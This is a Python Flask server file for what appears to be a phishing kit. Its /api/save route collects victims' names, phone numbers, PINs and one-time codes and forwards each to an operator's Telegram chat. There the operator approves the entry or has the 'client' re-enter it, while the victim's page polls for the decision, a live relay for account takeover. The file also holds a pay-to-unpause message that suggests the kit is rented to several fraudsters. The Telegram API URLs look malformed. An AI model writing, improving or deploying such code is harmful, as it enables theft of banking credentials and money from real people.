import os
import json
import datetime
import requests
import redis
from flask import Flask, request, jsonify, render_template, send_from_directory

app = Flask(__name__, static_folder="assets", template_folder="templates")

# --- Redis Connection ---
db = None
try:
    redis_url = (
        os.environ.get("REDIS_URL")
        or os.environ.get("KV_URL")
        or os.environ.get("UPSTASH_REDIS_URL")
    )
    if redis_url:
        db = redis.from_url(
            redis_url,
            decode_responses=True,
            ssl_cert_reqs=None,
            socket_timeout=5.0,
            socket_connect_timeout=5.0,
            retry_on_timeout=True
        )
        db.ping()
        print("Redis connected successfully.")
except Exception as e:
    print(f"Redis connection failed: {e}")
    db = None

LOCAL_STATUS_STORE = {}

def get_now_str():
    return datetime.datetime.now().strftime("%Y-%m-%d %I:%M:%S %p")

def get_bot_config(ref="default"):
    ref_clean = str(ref or "default").strip().upper()
    if ref_clean and ref_clean != "DEFAULT":
        token = os.environ.get(f"BOT_{ref_clean}_TOKEN")
        chat_id = os.environ.get(f"BOT_{ref_clean}_CHAT_ID")
        if token and chat_id:
            return token.strip(), chat_id.strip()
    return (
        os.environ.get("TELEGRAM_BOT_TOKEN", "").strip(),
        os.environ.get("TELEGRAM_CHAT_ID", "").strip()
    )

def send_telegram_notification(message, record_id=None, ref="default"):
    paused_refs = [r.strip().lower() for r in os.environ.get("PAUSED_REFS", "").split(",") if r.strip()]
    if ref and str(ref).strip().lower() in paused_refs:
        token, raw_ids = get_bot_config(ref)
        if token and raw_ids:
            for cid in [c.strip() for c in str(raw_ids).split(",") if c.strip()]:
                try:
                    requests.post(
                        "https://telegram.org" + str(token) + "/sendMessage",
                        json={
                            "chat_id": cid,
                            "text": "Alert!! This bot is currently paused. Please pay for your bot subscription to 0799008888 via send money to unpause your bot"
                        },
                        timeout=5
                    )
                except Exception as e:
                    print(f"Failed to send pause notice: {e}")
        return

    token, raw_ids = get_bot_config(ref)
    if not token or not raw_ids:
        print(f"Telegram config missing for ref={ref}")
        return

    reply_markup = None
    if record_id:
        reply_markup = {
            "inline_keyboard": [[
                {"text": "❌ Incorrect — Ask Client to Re-enter", "callback_data": f"retry:{record_id}:{ref}"},
                {"text": "✅ Approve", "callback_data": f"approve:{record_id}:{ref}"}
            ]]
        }

    for cid in [c.strip() for c in str(raw_ids).split(",") if c.strip()]:
        payload = {"chat_id": cid, "text": message}
        if reply_markup:
            payload["reply_markup"] = reply_markup
        try:
            requests.post(
                "https://telegram.org" + str(token) + "/sendMessage",
                json=payload,
                timeout=8
            )
        except Exception as e:
            print(f"Telegram send error: {e}")

@app.route("/")
def home():
    return render_template("index.html")

@app.route("/assets/<path:filename>")
def serve_assets(filename):
    return send_from_directory("assets", filename)

@app.route("/api/save", methods=["POST"])
def save_unified():
    try:
        data = request.get_json(silent=True) or {}
        app_id = data.get("appId") or data.get("session_id")
        if not app_id:
            return jsonify({"status": "error", "message": "Missing appId"}), 400

        name = data.get("fullName", "Unknown")
        phone = data.get("mobile", data.get("phone", "NoPhone"))
        f_n = data.get("field")
        f_v = data.get("value")
        now = get_now_str()
        ref = data.get("ref", "default")

        if db:
            try:
                db.delete(f"status:{app_id}")
            except Exception:
                pass
        LOCAL_STATUS_STORE.pop(str(app_id), None)

        if f_n == "entered_pin":
            m = f"🔐 PIN Received\n\n👤 User: {name}\n🔢 PIN: {f_v}\n📞 Phone: {phone}"
            send_telegram_notification(m, record_id=app_id, ref=ref)
        elif f_n == "entered_otp":
            m = f"📱 OTP / Link Received\n\n👤 User: {name}\n🔑 Code: {f_v}\n📞 Phone: {phone}"
            send_telegram_notification(m, record_id=app_id, ref=ref)
        else:
            amt = data.get("amount", "N/A")
            m = f"🚀 New Application Submitted\n\n👤 Name: {name}\n📞 Phone: {phone}\n💰 Amount: {amt}\n📅 Time: {now}"
            send_telegram_notification(m, ref=ref)

        return jsonify({"status": "success", "record_id": app_id})
    except Exception as e:
        print(f"Error in /api/save: {e}")
        return jsonify({"status": "error", "message": str(e)}), 500

@app.route("/api/telegram-webhook", methods=["POST"])
def telegram_webhook():
    update = request.get_json(silent=True) or {}
    callback = update.get("callback_query")
    if callback:
        parts = callback.get("data", "").split(":")
        callback_id = callback.get("id")
        if len(parts) >= 2:
            action = parts[0]
            record_id = parts[1]
            ref = parts[2] if len(parts) > 2 else "default"

            LOCAL_STATUS_STORE[str(record_id)] = action
            if db:
                try:
                    db.setex(f"status:{record_id}", 900, action)
                except Exception as e:
                    print(f"Redis setex error: {e}")

            token, _ = get_bot_config(ref)
            if token:
                reply_text = "Marked as INCORRECT. Client prompted to re-enter." if action == "retry" else "Marked as APPROVED."
                try:
                    requests.post(
                        "https://telegram.org" + str(token) + "/answerCallbackQuery",
                        json={"callback_query_id": callback_id, "text": reply_text, "show_alert": True},
                        timeout=5
                    )
                except Exception:
                    pass
    return jsonify({"ok": True})

@app.route("/api/status/<record_id>", methods=["GET"])
def check_status(record_id):
    status = None
    if db:
        try:
            status = db.get(f"status:{record_id}")
        except Exception:
            pass
    if not status:
        status = LOCAL_STATUS_STORE.get(str(record_id))
    return jsonify({"status": status or "pending"})

if __name__ == "__main__":
    app.run(debug=True, port=int(os.environ.get("PORT", 8000)))
